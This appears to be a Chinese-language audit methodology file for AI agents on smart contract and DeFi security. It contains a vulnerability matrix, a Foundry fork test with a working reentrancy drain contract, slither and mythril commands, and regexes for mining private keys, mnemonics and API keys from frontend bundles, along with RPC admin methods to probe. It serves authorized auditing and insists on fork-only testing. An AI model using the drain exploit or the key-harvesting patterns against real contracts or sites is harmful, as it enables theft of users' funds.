---
name: smart-contract-audit
description: 目标含 Solidity/智能合约、Web3 DApp、链上资产相关系统时调用——常见合约漏洞（重入/预言机/权限/签名）、审计工具(slither/mythril)、链上验证与影响判定。
tags:
  cwe: [CWE-682, CWE-367, CWE-284, CWE-347]
  attack: [T1195]
  class: [blockchain, solidity, smart-contract, web3]
---

# 智能合约与 Web3 DeFi 协议安全审计方法论

## 1. DeFi 与智能合约核心漏洞矩阵

| 漏洞类型 | 触发根因与代码特征 | 验证方法与复现策略 |
|---|---|---|
| **只读重入 (Read-Only Reentrancy)** | 外部 DeFi 协议在转账/销毁状态更新前，其查询视图函数（如 `get_virtual_price()`）返回扭曲的临时中间态价格 | 构造攻击合约，在借贷/清算协议调用重入回调期间读取受害池价格并发起借贷 |
| **经典重入 (Classic Reentrancy)** | 先执行外部 ETH/Token 转账（`call.value`），后修改内部账本状态变量，且未加重入锁 (`nonReentrant`) | 编写恶意合约在 `receive()` / `fallback()` 中递归重入提现函数 |
| **预言机操纵 (Oracle Manipulation)** | 直接采用 AMM（如 Uniswap V2/V3、Curve）的即时现货储备量（Reserves）作为资产定价依据 | 结合闪电贷（Flash Loan）借入巨额资产倾销打偏池子价格，低成本借出抵押物 |
| **首存通胀攻击 (ERC-4626 Inflation)** | 金库（Vault）首个存款人存入 1 wei 资产后直接捐赠巨额资产，使每份份额（Share）价值极高，致使后续小额存款因整数除法向下取整归零 | 本地 Fork 主网，模拟首存 1 wei + 直接 `transfer` 巨额底层资产，验证后续存款人份额损失 |
| **代理存储冲突 (Storage Collision)** | 代理合约（Proxy）与逻辑实现合约（Implementation）声明的继承结构或状态变量槽位（Storage Slots）定义不一致 | 对比反编译或源码的存储槽布局，检查逻辑合约变量是否覆盖了代理合约的管理员或实现指针 |
| **EIP-712 / 签名重放** | 签名消息体未包含 `nonce`、未绑定 `chainId` 或缺少 `verifyingContract` | 跨合约或跨链重放已授权签名，多次调用带 `permit` 的转账接口 |
| **未受控 delegatecall** | 目标合约将不可信的用户受控地址作为 `delegatecall` 的目标，导致自身存储空间被任意篡改 | 构造恶意逻辑合约覆盖 `owner` 变量或调用 `selfdestruct`（旧版本） |

---

## 2. Foundry 本地 Fork 复现工程体系

在审计 Web3 协议时，**本地 Fork 主网复现是唯一具备 100% 确定性的黄金验证标准**。绝对禁止在公开主网发起实质性资金转移交易。

### 2.1 Foundry 审计验证工程架构
```
audit-poc/
├── foundry.toml
└── test/
    └── ExploitProof.t.sol
```

### 2.2 确定性复现模版（`ExploitProof.t.sol`）
```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

interface IVulnerableProtocol {
    function deposit() external payable;
    function withdraw(uint256 amount) external;
    function getBalance(address user) external view returns (uint256);
}

contract ExploitProofTest is Test {
    IVulnerableProtocol public target;
    address public attacker = address(0x1337);
    address public victim = address(0xdead);

    function setUp() public {
        // 1. Fork 指定高度主网（通过环境变量传入 RPC 与区块高度，避免硬编码节点），确保链上状态确定性
        vm.createSelectFork(vm.envString("ETH_RPC_URL"), vm.envUint("FORK_BLOCK"));

        // 2. 绑定目标合约地址
        target = IVulnerableProtocol(0x1111111111111111111111111111111111111111);

        // 3. 配置测试者与受害者资金环境
        vm.deal(victim, 100 ether);
        vm.deal(attacker, 1 ether);

        vm.prank(victim);
        target.deposit{value: 100 ether}();
    }

    function testDeterministicExploit() public {
        vm.startPrank(attacker);
        
        uint256 attackerInitialBal = attacker.balance;
        
        // 执行利用逻辑：部署攻击合约或直接触发脆弱接口
        MaliciousReceiver receiver = new MaliciousReceiver(address(target));
        receiver.attack{value: 1 ether}();
        
        uint256 attackerFinalBal = attacker.balance;
        
        // 确定性断言：获利判定与受害资金清空
        assertGt(attackerFinalBal, attackerInitialBal);
        assertEq(address(target).balance, 0, "Protocol balance must be completely drained");
        
        vm.stopPrank();
    }
}

contract MaliciousReceiver {
    IVulnerableProtocol public target;
    uint256 public attackCount;

    constructor(address _target) {
        target = IVulnerableProtocol(_target);
    }

    function attack() external payable {
        target.deposit{value: msg.value}();
        target.withdraw(msg.value);
    }

    receive() external payable {
        if (address(target).balance >= 1 ether && attackCount < 10) {
            attackCount++;
            target.withdraw(1 ether);
        }
    }
}
```

### 2.3 执行复现与断言验证
```bash
forge test --match-contract ExploitProofTest -vvvv
```
- `-vvvv` 打印完整 EVM 堆栈追踪与 Call Traces，用于精确提取状态变更日志。

---

## 3. 自动化静态分析与符号执行集成

### 3.1 Slither 深度扫描配置
针对 Solidity 项目执行高效静态代码扫描：
```bash
slither . \
  --detect reentrancy-eth,reentrancy-no-eth,arbitrary-send-erc20,controlled-delegatecall,unchecked-transfer,storage-array \
  --exclude-dependencies \
  --json slither_report.json
```
- 重点关注高危判定：
  - `reentrancy-eth`：存在外部调用未遵守“检查-生效-交互”（Checks-Effects-Interactions）模式。
  - `arbitrary-send-erc20`：代币转账函数目标地址参数未做身份鉴权。

### 3.2 Mythril 符号求解关键路径
```bash
mythril analyze contracts/Vault.sol \
  --solc-json remappings.json \
  --execution-timeout 300 \
  --max-depth 24
```
- 求解破坏业务不变量（Invariant）的极端约束条件。

---

## 4. DApp 前端与 Web3 供应链安全

1. **前端私钥与凭据挖掘**：
   - 使用正则扫描前端 Webpack / Vite 打包生成的 `chunk-*.js`：
     - 私钥特征：`0x[a-fA-F0-9]{64}`
     - 助记词特征：12/24 个 BIP-39 单词组合
     - 第三方 API Key：Alchemy、Infura、Etherscan API Keys。
2. **RPC 节点未授权滥用**：
   - 检查前端暴露的 RPC 节点：
     - 尝试调用管理员私有方法：`eth_accounts`、`debug_traceTransaction`、`personal_unlockAccount`。
3. **Permit2 / 钓鱼调用链审计**：
   - 检查前端签发签名时的 `permit` 额度是否为 `type(uint256).max`，未授权第三方合约是否可通过中继签名窃取资产。

---

## 5. 链上测试安全边界与披露准则

- **只读原则**：主网仅允许只读交互（`cast call`、`cast code`、`cast storage`），绝对禁止向主网发送写交易。
- **Fork 隔离原则**：所有攻击路径与利用模拟必须在本地私有节点或 Foundry Anvil Fork 实例上完成。
- **证据交付**：漏洞报告必须提供可复现的 `ExploitProof.t.sol` 脚本、精确的区块高度、受影响函数反汇编/源码片段及修复建议（引入 OpenZeppelin `ReentrancyGuardUpgradeable`、使用 TWAP 或 Chainlink 预言机聚合等）。
